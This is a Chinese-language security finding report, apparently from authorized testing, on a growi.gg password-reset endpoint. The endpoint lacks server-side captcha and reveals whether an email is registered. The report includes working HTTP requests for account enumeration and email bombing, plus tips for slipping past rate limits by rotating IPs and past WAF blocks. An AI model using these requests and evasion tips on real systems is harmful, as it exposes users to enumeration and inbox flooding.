# growi.gg /api/auth/credentials/request — 服务端不强制 captcha + 邮箱存在性二态 oracle（枚举 & 邮件轰炸面）

## 结论
密码重置/邮箱验证触发接口 `POST /api/auth/credentials/request` 在服务端**不校验 captcha**，
且按邮箱是否存在返回可区分结果：已注册 → 200 `{"success":true}` 并**真实下发**重置/验证邮件；
不存在 → 500 `{"success":false,"error":{"type":"error","message":"Your provided email is invalid."}}`。
构成零成本账号枚举 oracle，并可对任意已知邮箱触发重置/验证码邮件（轰炸面）。

## 前置条件
- 无需任何账号、token 或 captcha 凭据。
- IP 级限流：认证端点连续约 **6 次**请求后返回 429 `Too many requests, please try again later.`；
  实测/复用时请求间隔 ≥2.5s，批量枚举需换出口 IP 分批。

## 请求与判据
### 1) 已注册邮箱（无 captcha）→ 真实触发重置邮件
```http
POST /api/auth/credentials/request HTTP/1.1
Host: growi.gg
Content-Type: application/json

{"type":"reset","email":"growitest1793957429@gmail.com"}
```
判据：HTTP/2 200 `{"success":true}`，且该邮箱真实收到重置/验证邮件。
（该邮箱为本次授权测试中自注册的测试邮箱，作为已知注册正对照。）

### 2) 不存在邮箱 → 可区分错误（枚举 oracle）
```http
POST /api/auth/credentials/request HTTP/1.1
Host: growi.gg
Content-Type: application/json

{"type":"reset","email":"no-such-user-9f3a2b@gmail.com"}
```
判据：HTTP/2 500 `{"success":false,"error":{"type":"error","message":"Your provided email is invalid."}}`
—— 与已注册邮箱的 200 形成二值 oracle，按响应码/文案即可批量判定邮箱是否注册。

### 3) type=verify 同样不校验 captcha
同一接口改 `{"type":"verify","email":"<已注册邮箱>"}` → 200 `{"success":true}`，
触发 **4 位验证码**邮件（轰炸面，可对任意已知邮箱反复触发）。

## 失败时的常见原因
- 返回 **429**：触发认证端点 IP 级限流（约 6 次/窗口）。降低频率（≥2.5s/请求）或等窗口恢复/换出口 IP 后继续。
- 返回 200 但收不到邮件：多为邮箱投递延迟或收件箱问题；**枚举判定不受影响**（判据只看 200/500 差异，不依赖收信）。
- 响应被 CDN/WAF 拦截或非 JSON：换用带正常 UA/Content-Type 的客户端重试。

## 前后端对照（佐证）
前端 `LoginForgot` 组件仅在 `Ts()` 为假时才要求 captcha（前端条件式），
而服务端对 `request` **未做强制校验**（实测无 captcha 即 200）——前端有条件、服务端无兜底。

## 佐证（对照组）
同一接口连续请求约 6 次后返回 429，说明存在 IP 级限流，
但枚举与发信本身确实无需 captcha，限流只影响吞吐不封堵漏洞。

## 出处
2026-11-06，本机 python requests 与 curl 直连 https://growi.gg 实测（task#48，限速 ≥2.5s/请求，
证据文件 i9944/req_own.out、req_none.out、probe_auth.py）。